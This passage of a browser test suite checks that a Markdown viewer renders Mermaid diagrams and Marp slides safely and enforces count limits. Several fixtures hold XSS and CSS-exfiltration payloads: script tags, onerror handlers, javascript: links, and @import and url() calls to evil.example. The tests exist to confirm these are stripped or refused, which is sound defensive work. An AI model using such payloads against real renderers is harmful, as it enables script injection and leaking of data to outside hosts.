    expect(states.badCode).toContain("A --> --> ??? broken");
    expect(states.badPreHidden).toBe(false);
    expect(states.hugeState).toBe("skipped");
    expect(states.hugeNote).toContain("too large");
    expect(states.hugeCodeLen).toBeGreaterThan(MAX_MERMAID_CHARS);
  });

  test("Mermaid の図が多すぎるときは上限までで止め、残りはわけを出してコードのまま見せる", async () => {
    const blocks = Array.from({ length: MAX_MERMAID_DIAGRAMS + 1 }, (_, i) => `\`\`\`mermaid\ngraph LR\n  N${i} --> M${i}\n\`\`\`\n`);
    writeFileSync(onDisk("docs/mermaid-many.md"), `# たくさんの図\n\n${blocks.join("\n")}`);
    core.layout.write(layoutWith(mdViewer("doc", "docs/mermaid-many.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    await page.waitForFunction(`(() => {
      const root = document.querySelector(".markdown-host")?.shadowRoot;
      const blocks = [...(root?.querySelectorAll(".md-mermaid-block") ?? [])];
      return blocks.length === ${MAX_MERMAID_DIAGRAMS + 1} && blocks.every((b) => b.dataset.mermaid && b.dataset.mermaid !== "rendering");
    })()`, { timeout: 25_000 });

    const counts = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      const blocks = [...root.querySelectorAll(".md-mermaid-block")];
      return {
        rendered: blocks.filter((b) => b.dataset.mermaid === "rendered").length,
        skipped: blocks.filter((b) => b.dataset.mermaid === "skipped").length,
        lastNote: blocks.at(-1)?.querySelector(".md-mermaid-note")?.textContent ?? "",
        lastCode: blocks.at(-1)?.querySelector("pre code")?.textContent ?? "",
      };
    })()`)) as { rendered: number; skipped: number; lastNote: string; lastCode: string };

    expect(counts.rendered).toBe(MAX_MERMAID_DIAGRAMS);
    expect(counts.skipped).toBe(1);
    expect(counts.lastNote).toContain(`limit ${MAX_MERMAID_DIAGRAMS}`);
    expect(counts.lastCode).toContain(`N${MAX_MERMAID_DIAGRAMS}`);
  });

  test("悪い Mermaid 図（click・href・script・onerror）でリンクもスクリプトも残らず、押しても何も動かない", async () => {
    const source = [
      "# 悪い Mermaid",
      "",
      "```mermaid",
      // 外の CSS を渡す %%{init}%% は、別のテストのとおり描く前に断る。ふつうの指示は、そのまま描く。
      '%%{init: {"theme": "dark"}}%%',
      "flowchart TD",
      '  A["<script>window.__pwned=\'mmd_script\'</script>SafeA"] --> B["<img src=x onerror=window.__pwned=\'mmd_img\'>SafeB"]',
      '  B --> C["<a href=https://evil.example/link>SafeC</a>"]',
      '  click A "https://evil.example/click" "tooltip"',
      '  click B "javascript:window.__pwned=\'mmd_click\'"',
      "  click C callbackFn",
      "```",
      "",
    ].join("\n");
    writeFileSync(onDisk("docs/mermaid-evil.md"), source);
    core.layout.write(layoutWith(mdViewer("doc", "docs/mermaid-evil.md")));

    await openSpace(DEVICES.desktop, "window.callbackFn = () => { window.__pwned = 'callback'; };");
    await untilMarkdown();
    await page.waitForFunction(`(() => {
      const root = document.querySelector(".markdown-host")?.shadowRoot;
      const block = root?.querySelector(".md-mermaid-block");
      return Boolean(block && block.dataset.mermaid && block.dataset.mermaid !== "rendering");
    })()`);

    const urlBefore = page.url();
    const audit = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      const block = root.querySelector(".md-mermaid-block");
      const stageShadow = block.querySelector(".md-mermaid-stage")?.shadowRoot;
      const svg = stageShadow?.querySelector("svg");
      const forbidden = svg ? svg.querySelectorAll("script, foreignObject, a, iframe, object, embed").length : -1;
      const badAttrs = [];
      if (svg) {
        for (const el of [svg, ...svg.querySelectorAll("*")]) {
          for (const attr of el.attributes) {
            const name = attr.localName.toLowerCase();
            const val = attr.value.trim().toLowerCase();
            if (name.startsWith("on")) badAttrs.push(\`\${el.localName}[\${attr.name}]\`);
            if (name === "href" && !val.startsWith("#")) badAttrs.push(\`\${el.localName}[\${attr.name}=\${attr.value}]\`);
            if (val.includes("evil.example") || val.includes("javascript:")) badAttrs.push(\`\${el.localName}[\${attr.name}=\${attr.value}]\`);
          }
          if (el.localName === "style" && (el.textContent.includes("@import") || el.textContent.includes("evil.example"))) {
            badAttrs.push("style:outside");
          }
        }
        // 図の中のノードを全部クリックしても何も動かないこと。
        for (const node of svg.querySelectorAll("g, rect, text")) {
          node.dispatchEvent(new MouseEvent("click", { bubbles: true }));
        }
      }
      return {
        state: block.dataset.mermaid,
        hasSvg: Boolean(svg),
        forbidden,
        badAttrs,
        markup: svg?.outerHTML ?? "",
        pwned: window.__pwned ?? null,
      };
    })()`)) as { state: string; hasSvg: boolean; forbidden: number; badAttrs: string[]; markup: string; pwned: unknown };

    expect(audit.state).toBe("rendered");
    expect(audit.hasSvg).toBe(true);
    expect(audit.forbidden).toBe(0);
    expect(audit.badAttrs).toEqual([]);
    expect(audit.pwned).toBeNull();
    expect(audit.markup).not.toContain("<script");
    expect(audit.markup).not.toContain("@import");
    expect(audit.markup).not.toContain("url(https://evil.example");
    expect(page.url()).toBe(urlBefore);
    expect((await context.pages()).length).toBe(1);
  });

  test("Mermaid の classDef / style に外部 url() を入れた図は描画前に断り、外へ何も送らずコードのまま見せる", async () => {
    const source = [
      "# 外部 CSS を入れた Mermaid",
      "",
      "```mermaid",
      "flowchart TD",
      "  A --> B",
      "  style A fill:url(https://evil.example/leak.png)",
      "```",
      "",
    ].join("\n");
    writeFileSync(onDisk("docs/mermaid-style-evil.md"), source);
    core.layout.write(layoutWith(mdViewer("doc", "docs/mermaid-style-evil.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    await page.waitForFunction(`(() => {
      const root = document.querySelector(".markdown-host")?.shadowRoot;
      const block = root?.querySelector(".md-mermaid-block");
      return Boolean(block && block.dataset.mermaid && block.dataset.mermaid !== "rendering");
    })()`);

    const state = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      const block = root.querySelector(".md-mermaid-block");
      return {
        mermaid: block.dataset.mermaid,
        error: block.querySelector(".md-mermaid-error")?.textContent ?? "",
        code: block.querySelector("pre code")?.textContent ?? "",
      };
    })()`)) as { mermaid: string; error: string; code: string };

    expect(state.mermaid).toBe("failed");
    expect(state.error).toContain("External CSS references");
    expect(state.code).toContain("style A fill:url(https://evil.example/leak.png)");
  });

  test("手元から読む画像が多すぎるときは、決めた数までで読み、残りは枠と知らせを出す", async () => {
    const extra = 3;
    const pixel = stripes(2, 2, 200);
    mkdirSync(onDisk("docs/many-img"), { recursive: true });
    for (let at = 0; at < MAX_MARKDOWN_IMAGES + extra; at++) writeFileSync(onDisk(`docs/many-img/p${at}.png`), pixel);
    const lines = Array.from({ length: MAX_MARKDOWN_IMAGES + extra }, (_, at) => `![pic ${at}](./many-img/p${at}.png)`);
    writeFileSync(onDisk("docs/many-images.md"), `# 画像がたくさん\n\n${lines.join("\n\n")}\n`);
    core.layout.write(layoutWith(mdViewer("doc", "docs/many-images.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    // 1 枚に sh を 3 回動かし、200 枚で 600 回になる。手元では 1.5 秒ほど、CPU を 2 倍の数で取り合うと 11 秒ほどかかる。
    await page.waitForFunction(`(() => {
      const root = document.querySelector(".markdown-host")?.shadowRoot;
      return (root?.querySelectorAll(".md-local-image img") ?? []).length >= ${MAX_MARKDOWN_IMAGES};
    })()`, { timeout: 25_000 });
    // 画面は何枚かを並べて読み、core も並べて動かす。1 枚ずつ待たない。
    expect(mostRunning).toBeGreaterThan(1);

    const summary = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      return {
        drawn: root.querySelectorAll(".md-local-image img").length,
        notes: [...root.querySelectorAll(".md-image-note")].map((el) => el.textContent ?? ""),
      };
    })()`)) as { drawn: number; notes: string[] };

    expect(summary.drawn).toBe(MAX_MARKDOWN_IMAGES);
    expect(summary.notes.length).toBe(extra);
    expect(summary.notes[0]).toBe(`Image not loaded (limit ${MAX_MARKDOWN_IMAGES} images): pic ${MAX_MARKDOWN_IMAGES}`);
  });

  test("捨てた Markdown の Mermaid は、順番待ちのまま描き続けない", async () => {
    const blocks = Array.from({ length: MAX_MERMAID_DIAGRAMS }, (_, at) => ["```mermaid", "flowchart TD", `  A${at} --> B${at}`, "```"].join("\n"));
    const file = onDisk("docs/mermaid-queue.md");
    writeFileSync(file, `# たくさんの図\n\n${blocks.join("\n\n")}\n`);
    core.layout.write(layoutWith(mdViewer("doc", "docs/mermaid-queue.md")));

    // 書き換えを見つけるより先に 30 枚を描き終えないよう、Mermaid の本体が届くのを、本文を捨てるまで止めておく。
    // 1 枚目は本体を待って止まり、残りは順番待ちのまま。
    let release = () => {};
    const released = new Promise<void>((resolve) => {
      release = resolve;
    });
    // 計測用の仮の箱（.mermaid-measure）が body に入った回数を数える。描き始めた図の数と同じだけ増える。
    await openSpace(
      DEVICES.desktop,
      `const realSetInterval = setInterval; setInterval = (fn, ms, ...rest) => realSetInterval(fn, ms === 5000 ? 250 : ms, ...rest);
      window.__measured = 0;
      new MutationObserver((records) => {
        for (const record of records) {
          for (const node of record.addedNodes) {
            if (node.nodeType === 1 && node.classList.contains("mermaid-measure")) window.__measured++;
          }
        }
      }).observe(document, { childList: true, subtree: true });`,
      { name: "mermaid.core", release: released },
    );
    await untilMarkdown();
    await page.waitForFunction("window.__measured === 1");

    // 図のない内容に書き換えると、前の本文（と順番待ちの図）は捨てられる。
    writeFileSync(file, "# 書き換えた\n");
    const later = Date.now() / 1000 + 60;
    utimesSync(file, later, later);
    await page.waitForFunction(`(() => {
      const root = document.querySelector(".markdown-host")?.shadowRoot;
      return Boolean(root?.querySelector("article.md")?.textContent?.includes("書き換えた"));
    })()`);

    // 走っていた 1 件が終わるだけで、捨てた図は描かない。描き続けるなら、1 件が終わると次の箱がすぐに入る。
    release();
    await page.waitForFunction('!document.querySelector(".mermaid-measure")');
    expect(await page.evaluate("window.__measured")).toBe(1);
  });

  test("Mermaid の %%{init}%% で CSS を渡す図は断り、fontFamily の指示は効かない", async () => {
    const source = [
      "# init の指示",
      "",
      "```mermaid",
      '%%{init: {"fontFamily": "monospace; background-image: url(https://evil.example/leak.png)"}}%%',
      "flowchart TD",
      "  A --> B",
      "```",
      "",
      "```mermaid",
      '%%{init: {"fontFamily": "EvilFont"}}%%',
      "flowchart TD",
      "  C --> D",
      "```",
      "",
    ].join("\n");
    writeFileSync(onDisk("docs/mermaid-init.md"), source);
    core.layout.write(layoutWith(mdViewer("doc", "docs/mermaid-init.md")));

    await openSpace(DEVICES.desktop);
    await untilMarkdown();
    await page.waitForFunction(`(() => {
      const blocks = [...(document.querySelector(".markdown-host")?.shadowRoot?.querySelectorAll(".md-mermaid-block") ?? [])];
      return blocks.length === 2 && blocks.every((b) => b.dataset.mermaid && b.dataset.mermaid !== "rendering");
    })()`);

    const state = (await page.evaluate(`(() => {
      const root = document.querySelector(".markdown-host").shadowRoot;
      const [css, font] = [...root.querySelectorAll(".md-mermaid-block")];
      return {
        cssState: css.dataset.mermaid,
        cssError: css.querySelector(".md-mermaid-error")?.textContent ?? "",
        fontState: font.dataset.mermaid,
        fontSvg: font.querySelector(".md-mermaid-stage")?.shadowRoot?.querySelector("svg")?.outerHTML ?? "",
      };
    })()`)) as { cssState: string; cssError: string; fontState: string; fontSvg: string };

    // CSS を渡す指示は、計測でライブ DOM に入る前に断る（外へのリクエストは afterEach で見る）。
    expect(state.cssState).toBe("failed");
    expect(state.cssError).toContain("External CSS references");
    // ふつうの名前でも、図の中から fontFamily は変えさせない。
    expect(state.fontState).toBe("rendered");
    expect(state.fontSvg).not.toContain("EvilFont");
  });

  test("Marp スライドは sandbox の iframe (srcdoc) で描き、PC でボタンとキー（←→）と Scroll 切り替えが動く", async () => {
    const deck = [
      "---",
      "marp: true",
      "theme: gaia",
      "paginate: true",
      "---",
      "<style>",
      "section { background: #1e293b; color: #f8fafc; }",
      "h1 { color: #38bdf8; }",
      "</style>",
      "",
      "# 1枚目のスライド",
      "",
      "数式 $E = mc^2$ と絵文字 :rocket:",
      "",
      "![手元の画像](./shots/local.png)",
      "![外の画像](https://evil.example/remote.png)",
      "",
      "---",
      "![bg](https://evil.example/bg.png)",
      "## 2枚目のスライド",
      "",
      "```ts",
      "const ok = true;",
      "```",
      "",
      "---",
      "## 3枚目のスライド",
      "",
      "おわり。",
      "",
    ].join("\n");
    writeFileSync(onDisk("docs/slides.md"), deck);
    core.layout.write(layoutWith(mdViewer("doc", "docs/slides.md")));

    await openSpace(DEVICES.desktop);
    await page.waitForSelector(".marp-view iframe.marp-iframe");

    const initial = (await page.evaluate(`(() => {
      const iframe = document.querySelector(".marp-view iframe.marp-iframe");
      return {
        hasSandbox: iframe.hasAttribute("sandbox"),
        sandboxValue: iframe.getAttribute("sandbox"),
        hasSrc: iframe.hasAttribute("src"),
        srcdoc: iframe.getAttribute("srcdoc") ?? "",
        counter: document.querySelector(".viewer .head [data-slide-counter]")?.textContent ?? "",
        facts: document.querySelector(".viewer .head small")?.textContent ?? "",
      };
    })()`)) as {
      hasSandbox: boolean;
      sandboxValue: string | null;
      hasSrc: boolean;
      srcdoc: string;
      counter: string;
      facts: string;
    };

    expect(initial.hasSandbox).toBe(true);
    expect(initial.sandboxValue).toBe("");
    expect(initial.hasSrc).toBe(false);
    expect(initial.counter).toBe("1 / 3");
    expect(initial.facts).toContain("3 slides");
    expect(initial.srcdoc).toContain('<div class="marpit">');
    expect(initial.srcdoc).toContain("1枚目のスライド");
    expect(initial.srcdoc).toContain("#1e293b");
    expect(initial.srcdoc).not.toContain("fonts.bunny.net");
    expect(initial.srcdoc).not.toContain("evil.example");
    expect(initial.srcdoc).not.toContain("<img");

    // ビューアーを押してフォーカスを移し、矢印キーとボタンで前後にめくる。
    await page.locator(".viewer").click();
    await page.keyboard.press("ArrowRight");
    await until(async () => (await page.$eval(".viewer .head [data-slide-counter]", (el) => el.textContent)) === "2 / 3");
    expect(await page.$eval("iframe.marp-iframe", (el) => el.getAttribute("srcdoc") ?? "")).toContain("2枚目のスライド");

    await page.locator('.viewer .head [aria-label="Next slide"]').click();
    await until(async () => (await page.$eval(".viewer .head [data-slide-counter]", (el) => el.textContent)) === "3 / 3");
    expect(await page.$eval("iframe.marp-iframe", (el) => el.getAttribute("srcdoc") ?? "")).toContain("3枚目のスライド");

    await page.keyboard.press("ArrowLeft");
    await until(async () => (await page.$eval(".viewer .head [data-slide-counter]", (el) => el.textContent)) === "2 / 3");

    await page.keyboard.press("Home");
    await until(async () => (await page.$eval(".viewer .head [data-slide-counter]", (el) => el.textContent)) === "1 / 3");

    await page.keyboard.press("End");
    await until(async () => (await page.$eval(".viewer .head [data-slide-counter]", (el) => el.textContent)) === "3 / 3");

    // Scroll モードに切り替えると 3 枚が縦に並ぶ。
    await page.locator('.viewer .head button[title="Scroll through slides"]').click();
    await page.waitForSelector(".marp-scroll .marp-item:nth-child(3)");
    const captions = (await page.$$eval(".marp-scroll .marp-caption", (els) => els.map((e) => e.textContent))) as string[];
    expect(captions).toEqual(["1 / 3", "2 / 3", "3 / 3"]);
  });

  test("iPhone では Marp スライドの下の帯に前と次が出て、タップでめくれる", async () => {
    const deck = "---\nmarp: true\n---\n# 最初のスライド\n\n---\n## 次のスライド\n\n---\n## 最後のスライド\n";
    writeFileSync(onDisk("docs/mobile-slides.md"), deck);
    core.layout.write(layoutWith(mdViewer("doc", "docs/mobile-slides.md")));

    await openSpace(DEVICES.iphone);
    const tap = async (selector: string) => {
      const { x, y, width, height } = await page.$eval(selector, (node) => node.getBoundingClientRect().toJSON() as Record<string, number>);
      await page.touchscreen.tap((x ?? 0) + (width ?? 0) / 2, (y ?? 0) + (height ?? 0) / 2);
    };
    await tap(".terminals .tab:nth-child(2)");
    await page.waitForSelector(".marp-view iframe.marp-iframe");
    await page.waitForSelector('.viewer-keys [aria-label="Next slide"]');

    const counter = () => page.$eval(".viewer-keys [data-slide-counter]", (el) => el.textContent ?? "");
    expect(await counter()).toBe("1 / 3");

    await tap('.viewer-keys [aria-label="Next slide"]');
    await until(async () => (await counter()) === "2 / 3");
    expect(await page.$eval("iframe.marp-iframe", (el) => el.getAttribute("srcdoc") ?? "")).toContain("次のスライド");

    await tap('.viewer-keys [aria-label="Previous slide"]');
    await until(async () => (await counter()) === "1 / 3");
    expect(await page.$eval("iframe.marp-iframe", (el) => el.getAttribute("srcdoc") ?? "")).toContain("最初のスライド");
  });

  test("悪い Marp スライド（script・onerror・javascript:・style 脱出・外部 CSS）で何も動かず、スライド数の上限も守る", async () => {
    const evilSlide = [
      "---",
      "marp: true",
      "---",
      "<style>",
      '@import "https://evil.example/leak.css";',
      "section { background: url(https://evil.example/bg.png); color: #222; }",
      "</style>",
      "",
      "# 安全なスライド",
      "",
      '<script>parent.__pwned = "marp_script"; window.__pwned = "marp_script";</script>',
      '<img src="x" onerror="parent.__pwned=\'marp_onerror\'">',
      '<div onclick="parent.__pwned=\'marp_click\'">本文</div>',
      '<iframe src="https://evil.example/frame"></iframe>',
      '<a href="javascript:parent.__pwned=\'marp_js\'">JS</a>',
      "<style>body{}</style><script>parent.__pwned='marp_breakout'</script>",
      "",
    ].join("\n");
    writeFileSync(onDisk("docs/marp-evil.md"), evilSlide);
    core.layout.write(layoutWith(mdViewer("doc", "docs/marp-evil.md")));

    await openSpace(DEVICES.desktop);
    await page.waitForSelector(".marp-view iframe.marp-iframe");
    await new Promise((resolve) => setTimeout(resolve, 300));

    const audit = (await page.evaluate(`(() => {
      const iframe = document.querySelector(".marp-view iframe.marp-iframe");
      return {
        sandbox: iframe.getAttribute("sandbox"),
        srcdoc: iframe.getAttribute("srcdoc") ?? "",
        pwned: window.__pwned ?? null,
      };
    })()`)) as { sandbox: string | null; srcdoc: string; pwned: unknown };

    expect(audit.sandbox).toBe("");
    expect(audit.pwned).toBeNull();
    expect(audit.srcdoc).toContain("安全なスライド");
    for (const bad of ["<script", "marp_script", "marp_onerror", "marp_click", "marp_breakout", "onerror", "onclick", "evil.example", "@import", "<iframe", "javascript:"]) {
      expect(audit.srcdoc).not.toContain(bad);
    }
  });

  test("Marp スライドのリンクは押せず、行き先を文字で見せる（スライドが消えない）", async () => {
    const deck = ["---", "marp: true", "---", "# リンクのスライド", "", "[例のページ](https://example.com/page)", ""].join("\n");
    writeFileSync(onDisk("docs/marp-link.md"), deck);
    core.layout.write(layoutWith(mdViewer("doc", "docs/marp-link.md")));

    await openSpace(DEVICES.desktop);
    await page.waitForSelector(".marp-view iframe.marp-iframe");
    const srcdoc = await page.$eval("iframe.marp-iframe", (el) => el.getAttribute("srcdoc") ?? "");
    expect(srcdoc).toContain("リンクのスライド");
    // 行き先は、押せない文字と title で見せる。href は残さない。
    expect(srcdoc).toContain("例のページ (https://example.com/page)");
    expect(srcdoc).toContain('title="https://example.com/page"');
    expect(srcdoc).not.toContain("<a href");

    // 押しても、iframe はどこへも動かず、スライドのまま（外へのリクエストと CSP 違反は afterEach で見る）。
    const frame = await (await page.$(".marp-view iframe.marp-iframe"))?.contentFrame();
    expect(await frame?.$eval("a", (el) => el.getAttribute("href"))).toBeNull();
    await frame?.click("a");
    await new Promise((resolve) => setTimeout(resolve, 300));
    expect(await frame?.$eval("h1", (el) => el.textContent)).toBe("リンクのスライド");
  });

  test("Marp スライドが上限を超えるときは先頭だけを描き、枚数の上限を知らせる", async () => {
    const manySlides = `---\nmarp: true\n---\n${Array.from({ length: MAX_MARP_SLIDES + 5 }, (_, i) => `# Slide ${i + 1}`).join("\n---\n")}`;
    writeFileSync(onDisk("docs/marp-many.md"), manySlides);
    core.layout.write(layoutWith(mdViewer("doc", "docs/marp-many.md")));

    await openSpace(DEVICES.desktop);
    await page.waitForSelector(".marp-notice");
    const notice = await page.$eval(".marp-notice", (el) => el.textContent ?? "");
    const counter = await page.$eval(".viewer .head [data-slide-counter]", (el) => el.textContent ?? "");
    expect(notice).toContain(`Showing first ${MAX_MARP_SLIDES} of ${MAX_MARP_SLIDES + 5} slides.`);
    expect(counter).toBe(`1 / ${MAX_MARP_SLIDES}`);
  });
});
